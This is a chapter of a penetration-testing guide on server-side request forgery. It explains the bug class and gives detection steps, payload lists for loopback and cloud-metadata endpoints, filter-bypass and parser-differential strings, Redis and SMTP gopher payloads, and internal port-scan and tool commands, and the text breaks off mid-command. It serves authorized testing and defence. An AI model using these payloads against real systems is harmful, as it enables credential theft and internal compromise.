# 06 — Server-Side Request Forgery (SSRF)

> **Level:** Zero → Research · **Impact:** Internal recon → cloud credential theft → internal service RCE → cloud and tenant takeover · **CWE-918** · **OWASP A10:2021**

---

## TL;DR

SSRF is a confused-deputy bug: the server takes a destination from an untrusted user and makes the request with its own network position, credentials, and trust. The dangerous part is not the outbound request; it is the **attacker-chosen destination** reaching loopback, RFC1918, link-local metadata, Unix sockets, or internal control planes. Detection is a callback plus a loopback differential; impact is whatever the server can reach. The reliable fix is a destination policy enforced at connect time (resolve → validate → pin), not a regex on the URL string.

---

## 1. First principles

### 1.1 The broken trust boundary

```python
@app.post("/api/fetch")
def fetch():
    url = request.get_json()["url"]
    r = requests.get(url, timeout=5)      # destination chosen by the caller
    return {"status": r.status_code, "body": r.text[:4096]}
```

The application intends "fetch a resource for the user". The implementation delegates the **destination decision** to the user. The request leaves from the application host, so it inherits:

- **Network position** — the app can reach `127.0.0.1`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16`, and internal DNS names that the tester cannot reach from the internet.
- **Ambient authority** — cloud instance-role credentials at `169.254.169.254`, Kubernetes service-account tokens, mTLS certificates, internal API keys in environment variables, proxy trust.
- **Parser authority** — the validator and the HTTP client may disagree about which part of the URL is the host, the port, or the path.

A URL is not a string; it is a **routing instruction**. Accepting one from an untrusted party is equivalent to accepting an IP address, a port, and a protocol from that party.

### 1.2 Root causes

- **No destination policy**: any URL is fetched; only syntax is checked.
- **Validation at the wrong layer**: regex on the raw string, then a different library parses and connects.
- **Hostname allowlist but redirects followed**: `https://allowed.example` → `302 http://169.254.169.254/`.
- **DNS validation without pinning**: resolve, check, then let the client resolve again (rebinding).
- **Scheme allowlist without address checks**: `https://` is allowed, but `https://127.0.0.1:8443/` is still loopback.
- **Implicit fetchers**: PDF/screenshot generators, image resizers, link previews, importers, OAuth discovery, webhook delivery, package installers, AI browsing tools.
- **Indirect sinks**: XXE, SVG `<image>`, PDF `/URI`, DOCX relationships, RSS `<link>`, markdown images, CSS `url()`, ffmpeg HLS playlists, ImageMagick delegates.
- **Response reflection**: the fetched body, status, or error is returned to the user, turning SSRF into a full-read primitive.

### 1.3 Variants map

| Variant | What you observe | Typical surface |
|---|---|---|
| **In-band / basic** | Full response body returned | Image proxy, URL preview, "fetch" API |
| **Semi-blind** | Status, length, timing, error text, partial body | Webhook tester, PDF generator, import job |
| **Blind** | Only an OOB callback (DNS/HTTP) | Webhook delivery, background workers, email rendering |
| **Stored / second-order** | URL saved, fetched later by a cron/worker | Avatars, feeds, integrations, monitoring |
| **Protocol smuggling** | `gopher://`/`dict://` speaks to non-HTTP services | Any fetcher that allows arbitrary schemes |
| **Parser-mediated** | SSRF through XML/SVG/PDF/office parsers | XXE, SVG, DOCX, PDF conversion |
| **DNS-only** | Only DNS resolution leaves the host | Strict egress, HTTPS-only, no HTTP callback |

---

## 2. Where it lives

| Surface | Typical input | Fetch behavior | Notes |
|---|---|---|---|
| Avatar/image from URL | `avatar_url`, `image`, `src` | download, resize, store | Often reflected in `<img>` |
| Image proxy / thumbnail | `url`, `u`, `source` | stream bytes | Best case: full body |
| PDF / screenshot service | `url`, `html` | headless browser | `file://`, internal, JS |
| Link preview / unfurl | `url` | GET HTML, parse OG tags | Semi-blind, cached |
| Webhook tester / integrations | `url`, `callback` | POST JSON | Blind; retries |
| Import from URL | `import_url`, `feed`, `file` | GET CSV/JSON/XML | Stored, parsed later |
| OAuth/OIDC discovery | `issuer`, `metadata_url` | GET `/.well-known/...` | Then fetches `jwks_uri` |
| SAML / SCIM configuration | `metadata_url`, `endpoint` | GET/POST XML/JSON | Enterprise SSO |
| RSS/Atom reader | `feed_url` | GET XML | Stored; cron refresh |
| URL shortener preview | `url` | GET, follow redirects | Redirect chains |
| Favicon / site info | `domain`, `host` | GET `/favicon.ico` | Internal port scan |
| Markdown / WYSIWYG export | `![alt](http://$COLLAB/x.png)` | render to PDF/email | Server-side renderer |
| Document conversion | uploaded file | LibreOffice, ImageMagick | Delegates, external refs |
| Uptime / monitoring probe | `url` | periodic GET | Second-order, repeated |
| CI / package manager | `repo_url`, `artifact` | git/npm/pip fetch | Internal git, registry |
| AI agent / browsing tool | `browse(url)`, `fetch` | browser or HTTP | New, often unfiltered |
| Kubernetes admission webhook | `url` | API server calls it | Cluster control plane |
| Service mesh `ext_authz` | `url` | Envoy calls it | Infrastructure |

Libraries that make this easy to get wrong: Python `requests`/`urllib`/`httpx`/`aiohttp`, Node `axios`/`node-fetch`/`got`, Java `HttpClient`/`RestTemplate`/`WebClient`/`okhttp`, .NET `HttpClient`/`WebRequest`, PHP `file_get_contents`/`curl_exec`, Ruby `Net::HTTP`/`open-uri`, Go `http.Get`. URL parsers with different rules: Python `urllib.parse`, WHATWG `URL` (browsers, Node), Java `URL`/`URI`, PHP `parse_url`, Go `net/url`, libcurl.

---

## 3. Detection ladder

### Level 0 — Recognize the signs

- Parameters: `url`, `uri`, `link`, `src`, `source`, `target`, `dest`, `redirect`, `return`, `callback`, `webhook`, `feed`, `image`, `avatar`, `proxy`, `fetch`, `load`, `import`, `host`, `domain`, `endpoint`, `next`, `continue`.
- Features: preview, unfurl, import, sync, connect, test, validate, probe, screenshot, convert, mirror, archive.
- Errors that leak the fetch stack: `requests.exceptions.ConnectionError`, `urllib.error.URLError`, `getaddrinfo failed`, `ECONNREFUSED`, `connect ETIMEDOUT`, `java.net.ConnectException`, `cURL error 7`, `Name or service not known`.
- Response-time differences between a valid public URL and a closed internal port.
- Server-side rendered remote content: OG images, PDFs, thumbnails, email templates.

### Level 1 — Canary callback

Start a listener you control:

```bash
# HTTP listener
python3 -m http.server 8000 --bind 0.0.0.0

# Or an OOB client with DNS + HTTP + SMTP
interactsh-client -v
```

Submit a unique URL:

```http
POST /api/fetch HTTP/1.1
Host: $HOST
Content-Type: application/json

{"url":"http://$COLLAB/ssrf-canary-7f3a"}
```

Confirm in the listener log:

- A DNS query and/or HTTP request with the unique path.
- The **source IP** is the target's egress, not your browser's IP.
- The **User-Agent** identifies the server library (`python-requests/2.x`, `Go-http-client/1.1`, `axios/1.x`, `okhttp/4.x`, `curl/8.x`, `Mozilla/5.0 ... HeadlessChrome/...`).

Negative control: `http://nonexistent-7f3a.invalid/` must fail without a callback. If it also produces a callback, your listener or DNS is misconfigured.

> If the URL is rendered in the browser (e.g., `<img src>`), the browser fetches it too. Check the source IP: server-side fetch comes from the target's egress range; browser fetch comes from your own IP.

### Level 2 — Confirm server-side reach

Loopback differential:

```text
http://127.0.0.1:80/        → 200 / app page / connection refused (fast)
http://127.0.0.1:1/         → connection refused (fast)
http://10.255.255.1:81/     → timeout (filtered)
```

Interpretation:

- Different errors for `:80` vs `:1` → the client distinguishes open/closed ports on loopback.
- A fast refusal for `127.0.0.1:1` and a timeout for a filtered address → the request is actually leaving the app's network namespace.
- A full body from `http://$HOST/` → in-band SSRF against the app itself.

Other confirmation probes:

```text
file:///etc/passwd
file:///C:/Windows/win.ini
http://localhost/
http://[::1]/
http://169.254.169.254/latest/meta-data/        (only if cloud metadata is in scope)
```

Do not dump metadata credentials to prove the bug. A `200` and the first line of `/latest/meta-data/` is enough; report credential exposure as an observation and stop.

### Level 3 — Characterize the primitive

- **Schemes**: `http`, `https`, `file`, `gopher`, `dict`, `ftp`, `sftp`, `ldap`, `jar`, `netdoc`, `phar`.
- **Redirects**: 301/302/303/307/308, cross-scheme, cross-host, maximum hops.
- **Ports**: open / closed / filtered timing; banners; TLS errors.
- **Response handling**: full body, status only, content-type filtered, size limit, HTML sanitization.
- **Header forwarding**: cookies, `Authorization`, `X-Forwarded-For`, custom headers.
- **DNS**: internal names (`metadata.google.internal`, `kubernetes.default.svc`), search domains.
- **Filters**: loopback, RFC1918, link-local, scheme, port, host allowlist, redirect blocking.

### Level 4 — Advanced and edge

- Parser differential between validator and fetcher (see §6).
- DNS rebinding with TTL 0 and multiple A records.
- CRLF/header injection to reach IMDSv2 or custom internal APIs.
- Stored/second-order fetch by a worker with different network access.
- Blind exfiltration through side effects (email, webhook, cache, logs).
- IPv6-only services, Unix sockets, cloud-specific metadata aliases.

---

## 4. Exploitation ladder

Impact tiers: **T1** callback only, **T2** internal read/recon, **T3** credential or state access, **T4** RCE / cloud takeover. Stop at the tier the engagement authorizes.

### 4.1 Minimal proof (T1)

One callback with a unique token, plus a loopback differential:

```text
http://$COLLAB/ssrf-7f3a
http://127.0.0.1:80/
http://127.0.0.1:1/
```

Report: "SSRF — server-side fetch confirmed by OOB callback from the target's egress IP; loopback port discrimination observed." Do not scan the internal network to "make sure".

### 4.2 Internal recon (T2)

Port behavior through the fetcher:

| Observation | Meaning |
|---|---|
| Immediate `Connection refused` | Host up, port closed |
| Timeout | Filtered / no route |
| `200` + banner/body | Service open |
| TLS handshake error | Port open, not TLS or wrong protocol |
| Different error text per port | Error oracle usable for scanning |

```bash
# Drive the vulnerable parameter through a small port list.
# Keep it slow; this is a scan of an authorized internal range only.
for p in 22 80 443 2375 3000 5000 6379 8080 8500 9000 9200 11211; do
  curl -s -o /dev/null -w "$p %{http_code} %{time_total}\n" \
    "https://$TARGET/api/fetch?url=http://127.0.0.1:$p/"
done
```

Common internal targets and proof paths:

| Port | Service | Read-only proof |
|---|---|---|
| 2375/2376 | Docker API | `/version`, `/containers/json` |
| 2379 | etcd | `/version`, `/v2/keys/?recursive=true` |
| 3000 | Grafana | `/api/health`, `/api/datasources` |
| 5000 | Docker registry | `/v2/_catalog` |
| 5601 | Kibana | `/api/status` |
| 6379 | Redis | `INFO` via `dict://` or gopher |
| 8080 | Jenkins / Tomcat | `/`, `/script`, `/manager/html` |
| 8200 | Vault | `/v1/sys/health` |
| 8500 | Consul | `/v1/agent/self`, `/v1/catalog/services` |
| 9000 | MinIO / PHP-FPM | `/minio/health/live`; FastCGI is binary |
| 9090 | Prometheus | `/api/v1/targets`, `/api/v1/query?query=up` |
| 9200 | Elasticsearch | `/_cat/indices?v`, `/_search?pretty` |
| 10250 | Kubelet | `/pods` (needs bearer token) |
| 11211 | Memcached | `stats` via gopher/dict |
| 15672 | RabbitMQ mgmt | `/api/overview` |
| 27017 | MongoDB | HTTP status line on the wire |

### 4.3 Cloud metadata (T2/T3)

The metadata service is a credential API reachable only from the instance. SSRF turns it into a remote credential API.

| Cloud | Endpoint | Required header | What it returns |
|---|---|---|---|
| **AWS IMDSv1** | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | none | Role name, then temporary keys |
| **AWS IMDSv2** | `http://169.254.169.254/latest/api/token` (PUT) | `X-aws-ec2-metadata-token-ttl-seconds` | Session token, then GET with `X-aws-ec2-metadata-token` |
| **AWS ECS** | `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | none | Task role credentials |
| **AWS EKS Pod Identity** | `http://169.254.170.23/v1/credentials` | `Authorization: Bearer <token file>` | Pod role credentials |
| **GCP** | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` | `Metadata-Flavor: Google` | OAuth access token |
| **Azure** | `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` | `Metadata: true` | Managed identity token |
| **DigitalOcean** | `http://169.254.169.254/metadata/v1.json` | none | Droplet metadata, SSH keys |
| **Alibaba** | `http://100.100.100.200/latest/meta-data/` | none | Instance role credentials |
| **Oracle** | `http://169.254.169.254/opc/v1/instance/` | none (v1); `Authorization: Bearer Oracle` (v2) | Instance metadata |
| **Tencent** | `http://metadata.tencentyun.com/latest/meta-data/` | none | Instance metadata |

AWS IMDSv2 flow, to understand why header control matters:

```http
PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 21600

HTTP/1.1 200 OK
X-aws-ec2-metadata-token: AQAE...

GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token: AQAE...
```

If the SSRF primitive cannot set headers or method, IMDSv2 blocks credential retrieval; `PUT` via gopher or CRLF injection may still work. IMDSv2 with `HttpPutResponseHopLimit=1` also blocks containers that are one hop away.

Other useful metadata paths:

```text
# AWS
/latest/meta-data/instance-id
/latest/meta-data/local-ipv4
/latest/meta-data/iam/security-credentials/<role>
/latest/user-data
/latest/dynamic/instance-identity/document
# GCP
/computeMetadata/v1/project/project-id
/computeMetadata/v1/instance/service-accounts/default/email
# Azure
/metadata/instance?api-version=2021-02-01
/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net
```

> **Scope rule:** metadata credentials are live secrets. Read the minimum (role name, key ID, expiry), do not use them against other services unless the engagement explicitly authorizes cloud impact, and never paste them into a report. See [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md).

### 4.4 Internal service exploitation

#### Redis (6379) via gopher

Redis speaks RESP over TCP. `gopher://` lets you send arbitrary bytes, so you can run commands without an HTTP wrapper.

```python
import urllib.parse

def gopher(host: str, port: int, payload: bytes) -> str:
    return f"gopher://{host}:{port}/_" + urllib.parse.quote(payload, safe="")

resp = (b"*1\r\n$4\r\nPING\r\n"
        b"*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$11\r\nSSRF_PROOF\r\n"
        b"*1\r\n$4\r\nSAVE\r\n")
print(gopher("127.0.0.1", 6379, resp))
```

A benign write proof is `CONFIG SET dir /tmp` + `CONFIG SET dbfilename ssrf-proof` + `SET` + `SAVE`, which creates an RDB file in `/tmp`. RCE paths (authorized lab only) include cron/SSH-key writes, `MODULE LOAD` of a rogue module, and `SLAVEOF`/`REPLICAOF` to a rogue master that serves a malicious module. Redis 6+ ACLs and `protected-mode` may block unauthenticated access; check `INFO` first.

#### Docker API (2375)

```http
GET /version HTTP/1.1
Host: 127.0.0.1:2375
```

Read-only: `/version`, `/info`, `/containers/json`, `/images/json`. If the API is unauthenticated, container creation with a host bind mount is a host compromise; that is T4 and needs explicit authorization and cleanup.

#### FastCGI / PHP-FPM (9000)

Gopherus builds a FastCGI record that sets `SCRIPT_FILENAME` to an existing PHP file and `PHP_VALUE`/`auto_prepend_file` to `php://input`, with the PHP code in the request body. This is a known RCE path when PHP-FPM is exposed and `allow_url_include` is on; use only in a lab or with explicit permission.

#### SMTP (25/587)

```text
gopher://127.0.0.1:25/_HELO%20localhost%0D%0AMAIL%20FROM%3A%3Cssrf%40localhost%3E%0D%0ARCPT%20TO%3A%3Cvictim%40localhost%3E%0D%0ADATA%0D%0ASubject%3A%20SSRF%20proof%0D%0A%0D%0Aproof%0D%0A.%0D%0AQUIT%0D%0A
```

This can send mail from the internal network. Do not send to real users; use a mailbox you control.

#### Other high-value services

| Service | Port | Primitive |
|---|---|---|
| Elasticsearch | 9200 | Index/document read, sometimes script RCE |
| Memcached | 11211 | Cache read/write, `stats` |
| Jenkins | 8080 | `/script` Groovy console if unauthenticated |
| Consul | 8500 | Service catalog, KV read, sometimes exec |
| etcd | 2379 | Cluster secrets, service-account tokens |
| Kibana | 5601 | Saved objects, index patterns |
| Prometheus | 9090 | Targets, labels, internal hostnames |
| Grafana | 3000 | Datasources, dashboards, admin API |
| Zabbix | 80/10051 | JSON-RPC API, default creds |
| MinIO | 9000 | Bucket listing, object read |
| RabbitMQ | 15672 | Queues, messages, definitions |
| Solr | 8983 | Cores, config, Velocity template RCE |
| Hadoop YARN | 8088 | Application submission → RCE |
| Spring Actuator | 8080 | `/actuator/env`, `/actuator/heapdump` |
| Envoy admin | 9901 | `/clusters`, `/config_dump`, `/stats` |
| Kubernetes API | 6443/443 | Secrets, pods, exec (needs token) |
| Kubelet | 10250 | `/pods`, `/run` (needs token) |
| MySQL | 3306 | Binary protocol; needs credentials/hash |
| MongoDB | 27017 | Wire protocol; HTTP status only |

### 4.5 Protocol smuggling

| Scheme | What it gives you | Notes |
|---|---|---|
| `http://`, `https://` | Normal HTTP | Redirects, headers, bodies |
| `gopher://` | Arbitrary TCP bytes | Redis, FastCGI, SMTP, Docker, memcached |
| `dict://` | Simple line protocol | Redis `INFO`, memcached `stats` |
| `file://` | Local file read | `/etc/passwd`, `C:/Windows/win.ini`, UNC |
| `ftp://` | FTP commands, bounce | Credential capture with a rogue server |
| `sftp://` | SSH file access | libcurl builds |
| `ldap://` | LDAP queries, JNDI | Java deserialization chains |
| `jar://` | Java archive read | `jar:http://...!/` |
| `netdoc://` | Java URL handler | Legacy file read |
| `phar://` | PHP archive metadata (automatic on PHP < 8.0) | Deserialization via file functions; PHP 8.0+ requires explicit `getMetadata()` |

`gopher://` URL rules: the payload starts after `/_`; `%0D%0A` is CRLF; `%00` is NUL; everything else is percent-encoded. Some clients strip `%00`; test.

### 4.6 Blind SSRF

When no response is returned:

- **OOB callback** proves the fetch; unique subdomain per probe (`7f3a.$COLLAB`).
- **Timing**: closed port → fast RST; filtered → timeout; open → banner/response.
- **Error oracle**: `Connection refused` vs `Timeout` vs `TLS error` distinguishes ports and services.
- **Redirect**: host a 302 to an internal URL; if the callback arrives, redirects are followed.
- **Side effects**: trigger an internal action that calls back to you (webhook, email, cache purge, URL preview).
- **DNS rebinding**: serve a hostname that alternates between a public IP (passes validation) and `127.0.0.1` (fetched later).

Blind SSRF is still high impact when the internal service has a side effect: create an admin user, send a password reset, enqueue a job, or write a file. Prove the smallest side effect and stop.

---

## 5. Contexts and payloads

### 5.1 Where the URL enters

| Context | Example | Encoding notes |
|---|---|---|
| Query parameter | `?url=http://...` | URL-encode once; some frameworks decode twice |
| JSON body | `{"url":"http://..."}` | JSON escapes; nested objects/arrays |
| Form body | `url=http%3A%2F%2F...` | `+` vs `%20` |
| Header | `X-Image-URL: http://...` | Header injection, CRLF |
| Path segment | `/proxy/http://...` | Path normalization |
| Webhook config | `{"callback":"http://..."}` | Stored, delivered later |
| SVG/XML | `<image href="http://...">` | Parser fetches external refs |
| PDF | `/URI (http://...)` | Viewer/generator fetches |
| Markdown | `![](http://...)` | Renderer fetches images |
| CSS | `@import url(http://...)` | Renderer fetches styles |
| RSS/Atom | `<link>http://...</link>` | Reader fetches |
| DOCX/XLSX | external relationship targets | Office parser fetches |
| OIDC | `issuer`, `jwks_uri` | Discovery then key fetch |

### 5.2 Loopback and address payloads

```text
http://127.0.0.1/
http://127.0.0.1:80/
http://localhost/
http://localhost:8080/
http://0/
http://127.1/
http://127.0.0.1./
http://2130706433/
http://0177.0.0.1/
http://0x7f000001/
http://0x7f.0.0.1/
http://[::1]/
http://[::ffff:127.0.0.1]/
http://[::ffff:7f00:1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/
http://127.0.0.1.nip.io/
http://localtest.me/
http://127.0.0.1.sslip.io/
```

`nip.io`, `sslip.io`, and `localtest.me` are public DNS services that resolve embedded IPs. Use them only in lab/authorized scope; they are a convenient way to bypass string-based loopback filters.

### 5.3 Metadata and internal-service payloads

```text
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.170.2/v2/metadata
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://100.100.100.200/latest/meta-data/
http://127.0.0.1:2375/version
http://127.0.0.1:6379/
http://127.0.0.1:8500/v1/agent/self
http://127.0.0.1:9200/_cat/indices?v
http://127.0.0.1:9090/api/v1/targets
http://127.0.0.1:10250/pods
```

### 5.4 Response handling

- **Full body**: read directly; best case.
- **Status only**: use status/error differences as an oracle.
- **Content-type filtered**: metadata returns `text/plain`; an image proxy may reject it. Try endpoints that return JSON (`/latest/dynamic/instance-identity/document`) or use a redirect.
- **Size limited**: read the first bytes; `/latest/meta-data/` is short.
- **HTML sanitized**: use it for recon, not script execution.

---

## 6. Bypass matrix

### 6.1 Address representations

| Representation | Example | Resolves to | Works with |
|---|---|---|---|
| Dotted decimal | `127.0.0.1` | loopback | Everything |
| Single integer | `2130706433` | `127.0.0.1` | libcurl, many resolvers |
| Octal | `0177.0.0.1` | `127.0.0.1` | libcurl, `inet_aton` |
| Hex | `0x7f000001` | `127.0.0.1` | libcurl, `inet_aton` |
| Mixed | `0x7f.0.0.1` | `127.0.0.1` | `inet_aton`-style parsers |
| Short | `127.1` | `127.0.0.1` | `inet_aton`, libcurl |
| Zero | `0` | `0.0.0.0` | Linux connects to localhost; platform-dependent |
| Trailing dot | `127.0.0.1.` | loopback (resolver-dependent) | Some DNS stacks |
| IPv6 loopback | `[::1]` | loopback | IPv6-enabled clients |
| IPv4-mapped IPv6 | `[::ffff:127.0.0.1]` | loopback | Dual-stack clients |
| IPv4-mapped hex | `[::ffff:7f00:1]` | loopback | Dual-stack clients |
| Zone ID | `[fe80::1%25eth0]` | link-local on interface | RFC 6874-aware clients |
| Wildcard DNS | `127.0.0.1.nip.io` | `127.0.0.1` | Any resolver |
| Localhost DNS | `localtest.me` | `127.0.0.1` | Any resolver |
| Fullwidth digits | `１２７.０.０.１` | `127.0.0.1` | WHATWG/IDNA normalization |
| Ideographic dot | `127。0。0。1` | `127.0.0.1` | WHATWG host parser |
| Enclosed digits | `①②⑦.⓪.⓪.①` | parser-dependent | Rare; test the exact stack |
| Percent-encoded | `%31%32%37.0.0.1` | `127.0.0.1` if decoded once | Depends on decode order |

### 6.2 Defense and bypass

| Defense | What it blocks | Bypass idea | Example |
|---|---|---|---|
| String denylist of `127.0.0.1` | Literal loopback | Alternate representation, DNS name | `http://2130706433/`, `http://127.1/`, `http://127.0.0.1.nip.io/` |
| RFC1918 regex | `10.`, `172.16-31`, `192.168.` | Encode the address, resolve a public name to private | `http://0x0a000001/`, `http://10.0.0.1.sslip.io/` |
| Link-local block | `169.254.` | Alternate metadata IP/DNS | `http://100.100.100.200/`, `http://metadata.google.internal/` |
| Scheme allowlist `https` | `http`, `gopher` | Use an allowed host that redirects | `https://allowed.example/r?to=http://127.0.0.1/` |
| Host allowlist exact match | Other hosts | Userinfo, suffix, subdomain, case | `http://allowed.example@127.0.0.1/`, `http://allowed.example.evil/` |
| Host suffix match | `allowed.example` | Register `allowed.example.evil` | `http://allowed.example.evil/` |
| Port allowlist 80/443 | Other ports | Redirect to another port; `:80` on internal | `http://127.0.0.1:80/` → 302 → `http://127.0.0.1:6379/` |
| Redirects disabled | 30x pivot | Direct target; find a same-origin open redirect | `http://127.0.0.1:2375/version` |
| DNS pinning | Rebinding | Multiple A records, TTL 0, new connection | `http://7f000001.1u.ms/` |
| Metadata IP block | `169.254.169.254` | DNS alias, IPv6 metadata, other clouds | `http://instance-data.ec2.internal/`, `http://metadata.google.internal/` |
| WAF URL rules | Known payload strings | Encode, JSON body, header, double-encode | `%2568%2574%2574%2570...` |
| `file://` blocked | Local file read | `gopher` to a local service, UNC path, `jar:` | `gopher://127.0.0.1:6379/_...` |
| Response content-type filter | Non-image responses | Find a JSON/text endpoint; use redirect; error oracle | `/latest/dynamic/instance-identity/document` |

### 6.3 Parser differentials

The validator usually runs before the fetcher. If they parse the URL differently, the validator checks one host and the fetcher connects to another.

| Component | Host interpretation | Quirk |
|---|---|---|
| WHATWG `URL` (browsers, Node) | Host after last `@`; `\` treated as `/` | `http://127.0.0.1\@allowed.example/` → host `127.0.0.1` |
| Python `urllib.parse` | Host after last `@`; no `\` normalization | `http://127.0.0.1\@allowed.example/` → host `allowed.example` |
| Java `java.net.URL` | Host after last `@` | IPv6 `getHost()` may include brackets |
| PHP `parse_url` | Host after last `@`; returns `false` on malformed | No IDNA normalization |
| Go `net/url` | Strict; rejects `\` in host | Fails closed on malformed input |
| libcurl | Userinfo before last `@`; accepts numeric IP forms | Does not treat `\` as `/` by default |

Classic mismatches:

```text
http://allowed.example@127.0.0.1/          # naive prefix check sees allowed.example
http://127.0.0.1#@allowed.example/          # fragment; fetcher goes to 127.0.0.1
http://allowed.example.evil/                # suffix match
http://evil-allowed.example/                # substring match
http://allowed.example:80@127.0.0.1/        # port/userinfo confusion
http://127.0.0.1\@allowed.example/          # WHATWG vs Python
http://allowed.example%00.evil/             # null byte; parser-dependent
http://allowed.example./                    # trailing dot
```

The lesson: **validate after parsing with the same library that will connect**, and validate the resolved IP, not the string.

### 6.4 CRLF and header injection

If the URL or a header value is concatenated into a raw request:

```text
http://127.0.0.1:80/%0d%0aX-aws-ec2-metadata-token:%20...
```

Some clients reject CRLF; some proxies normalize; some internal APIs accept it. Test in a lab. Header injection can also set `Host`, `Authorization`, or `Metadata-Flavor` when the fetcher allows custom headers from user input.

---

## 7. Blind / OOB / edge cases

### 7.1 DNS-only egress

If HTTP egress is blocked but DNS works, use unique names:

```text
http://7f3a.$COLLAB/
```

The resolver log proves the fetch even if the HTTP connection is dropped. Some resolvers do not forward private names; use a public authoritative domain you control.

### 7.2 HTTPS-only fetchers

An `https://`-only client still reaches internal TLS services:

```text
https://127.0.0.1:8443/
https://internal.example/
```

Certificate validation may fail; the error text (`x509: certificate signed by unknown authority`, `SSL: CERTIFICATE_VERIFY_FAILED`) still confirms reachability.

### 7.3 Proxy environment

If the app honors `HTTP_PROXY`/`HTTPS_PROXY`, requests may go through a corporate proxy that can reach more (or less) than the app. Test with a callback and inspect the `Via`/`X-Forwarded-For` headers.

### 7.4 Unix sockets

Some clients accept `http+unix://` or `unix://` paths. If the app exposes a configurable socket, it can reach Docker (`/var/run/docker.sock`), PHP-FPM, or MySQL without TCP. Most generic SSRF filters do not consider this.

### 7.5 Non-HTTP protocols

`file://` is the highest-signal edge case: it turns SSRF into arbitrary file read and often bypasses egress firewalls entirely. `jar:` and `netdoc:` are Java-specific file readers. `phar://` is PHP-specific: on PHP < 8.0, any file function on the wrapper auto-deserializes archive metadata (a deserialization chain); on PHP 8.0+, that only happens when code calls `Phar::getMetadata()`.

### 7.6 Second-order and cached fetches

A URL saved in a profile, feed, or integration may be fetched by a worker minutes later. The worker may have different network access (e.g., inside a private subnet) and may retry. Test with a delayed callback and a unique token; do not assume the request happens at save time.

### 7.7 Response caching

If the fetched response is cached (image proxy, preview), a single internal read can be retrieved repeatedly by anyone with the cache key. This raises impact and is worth documenting.

### 7.8 Cloud-specific edges

- **AWS**: `instance-data.ec2.internal` is an alias for the metadata service; IMDSv2 requires a token; ECS/EKS use different IPs and environment variables.
- **GCP**: `metadata.google.internal` resolves to `169.254.169.254`; the `Metadata-Flavor` header is mandatory; some clients forward it.
- **Azure**: `Metadata: true` is mandatory; the token endpoint needs `resource=`; API versions matter.
- **Kubernetes**: the API server is usually `kubernetes.default.svc`; the token is a file, so `file://` or LFI is needed unless the app already has it.

---

## 8. Chains

| Primitive | Chain | Result |
|---|---|---|
| SSRF + metadata | Read instance role → cloud API | Cloud takeover ([chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md)) |
| SSRF + Redis | `gopher` → `CONFIG SET`/`SLAVEOF` | File write or RCE |
| SSRF + Docker API | Create privileged container | Host compromise |
| SSRF + Jenkins | `/script` Groovy | RCE |
| SSRF + Kubernetes | API server + token | Cluster admin |
| SSRF + Elasticsearch | Index dump | Data breach |
| SSRF + internal admin | Bypass network ACL | Admin takeover |
| SSRF + open redirect | Allowed host redirects to internal | Filter bypass ([18-host-header-open-redirect-crlf.md](18-host-header-open-redirect-crlf.md)) |
| SSRF via XXE | XML parser fetches URL | File read/internal ([07-xxe.md](07-xxe.md)) |
| SSRF via upload | SVG/PDF/image parser fetches URL | Internal access ([11-file-upload.md](11-file-upload.md)) |
| SSRF + SMTP | Send mail from internal network | Phishing/spam (authorized test only) |
| SSRF + cloud storage | Read bucket via internal endpoint | Data exposure |

---

## 9. Real-world patterns

1. **PDF and screenshot generators** are browsers on the server. They fetch images, CSS, fonts, iframes, and `file://` URLs. A "download as PDF" feature is an SSRF and often a local file read.
2. **Link previews and unfurlers** fetch arbitrary URLs to build cards. The fetched title/image is stored and rendered, so the bug is both SSRF and stored content injection.
3. **Image proxies and resizers** are designed to fetch remote images. They often return the body, making them the best in-band SSRF surface.
4. **Webhooks and integrations** are blind by design but can be retried and can carry the app's signature headers. A webhook tester that returns the response is semi-blind.
5. **OAuth/OIDC discovery** fetches `issuer/.well-known/openid-configuration` and then `jwks_uri`. An attacker-controlled issuer can point both at internal services.
6. **Import-by-URL** (CSV, JSON, RSS, OPML, backup restore) often runs in a worker with broader network access and stores the result.
7. **Microservices and service meshes** add internal control planes: Envoy admin, Istio, Consul, etcd, Kubernetes. SSRF from an app pod can reach them even when the internet cannot.
8. **AI browsing/tool calls** introduce new fetchers with weak URL policies; treat every "browse this URL" tool as SSRF until proven otherwise.
9. **The 2019 Capital One incident** is the canonical cloud example: an SSRF reached the EC2 metadata service and the instance role had access to S3. The pattern, not the specific payload, is what repeats.

---

## 10. Tooling and automation

### 10.1 Manual and OOB

```bash
# Callback listener
interactsh-client -v

# Submit a canary through a saved request
curl -sk -X POST "https://$TARGET/api/fetch" \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://7f3a.$COLLAB/"}'

# Check a response for internal content
curl -sk "https://$TARGET/api/fetch?url=http://127.0.0.1:9200/_cat/indices?v"
```

Burp Suite: Repeater for manual probes, Collaborator for OOB, Intruder for port lists, and the "Collaborator Everywhere" extension to catch blind SSRF in headers.

### 10.2 ssrfmap

```bash
# Read a saved request and test the url parameter
python3 ssrfmap.py -r request.txt -p url -m readfiles

# Port scan module (authorized internal range only)
python3 ssrfmap.py -r request.txt -p url -m portscan --port 80,443,6379,9200
```

### 10.3 gopherus

```bash
# Generate a gopher payload for Redis
gopherus --exploit redis

# FastCGI / PHP-FPM
gopherus --exploit fastcgi

# MySQL (needs credentials)
gopherus --exploit mysql
```

### 10.4 ffuf and custom scripts

```bash
# Fuzz internal ports through the vulnerable parameter
ffuf -u "https://$TARGET/api/fetch?url=http://127.0.0.1:FUZZ/" \
  -w ports.txt -mc all -fs 0 -rate 5

# Fuzz hostnames
ffuf -u "https://$TARGET/api/fetch?url=http://FUZZ/" \
